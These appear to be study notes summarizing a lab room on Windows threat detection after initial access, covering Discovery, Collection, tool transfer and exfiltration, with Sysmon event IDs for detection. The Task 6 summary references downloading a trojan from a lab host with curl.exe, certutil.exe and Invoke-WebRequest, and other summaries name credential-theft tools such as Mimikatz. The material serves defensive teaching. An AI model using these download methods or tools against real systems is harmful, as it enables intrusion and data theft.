It takes hard work to keep all phases and commands in mind, but knowing what happens after Initial Access is vital to finding and stopping the threat before it causes a major impact (`major impact`).

### 📌 2. Key Takeaways

Four main takeaways stand out in the text:

* Discovery usually happens immediately after Initial Access and can be detected with Sysmon.
* Discovery focuses on identifying the victim, while Collection focuses on obtaining sensitive data.
* At any point during the attack, attackers can exfiltrate stolen data or download new malware.
* Attackers do not start with all the tools they need; they download new malware only if necessary.

---

### 🗺️ 4. Short Summary of Entire Progress in Windows Threat Detection 2

* **Task 1 (Introduction):** Post-exploitation choice (persistence vs. direct action), introduction to Discovery and Collection, and lab VM environment setup.
* **Task 2 (Discovery Overview):** Situational awareness (`situational awareness`), Discovery commands for files, users/groups, system/apps, network, and AV, as well as checking `net user Administrator` and `net.exe` in Sysmon.
* **Task 3 (Detecting Discovery):** Comparison between Discovery via CMD and GUI, building a process tree via `ProcessId` / `ParentProcessId`, and analyzing `invoice.pdf.exe` in Sysmon logs.
* **Task 4 (Collection Overview):** Searching secrets (Collection, Credential Access, Exfiltration), targets according to attacker motive (personal data, finance/crypto, corporate data), exfiltration channels, and checking saved passwords in Chrome, SSH keys, and internal PDF documents.
* **Task 5 (Detecting Collection):** Detection of manual and scripted data collection/archiving vs. Data Stealers (such as Gremlin stealer) and analysis of `stealer.exe` (created directory, searched extensions, PowerShell cmdlet for clipboard, and exfiltration domain).
* **Task 6 (Ingress Tool Transfer):** Transfer of additional tools (Seatbelt, Mimikatz, Remcos RAT, ransomware), reasons for multi-stage approach, and testing/detecting downloads from `[http://appsforfree.thm/trojan.exe](http://appsforfree.thm/trojan.exe)` via Chrome, `curl.exe`, `certutil.exe`, and PowerShell `Invoke-WebRequest`.
* **Task 7 (Conclusion):** Summarizing the post-exploitation chain and preparing for the next phases in Windows threat detection.

---

### 🛠️ 5. Closing This Module in Your Archive (SOC, Red Team, and DFIR)

* **SOC / Blue Team perspective:** Connect all phases from this room into one analytical mental model: **Discovery** (commands/process trees for mapping the environment) → **Collection / Credential Access** (access to browsers, keys, files, clipboard, or archiving) → **Ingress Tool Transfer / Exfiltration** (external network/DNS activities to download new payloads or exfiltrate data).
* **Red Team / Pentester perspective:** In approved simulations, each phase after initial access leaves distinct telemetry from process tree and command arguments during Discovery, through data access during Collection, to external HTTP/HTTPS/DNS calls during Tool Transfer and Exfiltration.
* **DFIR perspective:** In a real forensic investigation, the strongest narrative is built when you merge the timeline (`timeline`), process tree (Sysmon `Event ID 1`), file artifacts (`Event ID 11` and modified/archived files), and network traces (`Event ID 3` / `22`) into a single coherent incident report.
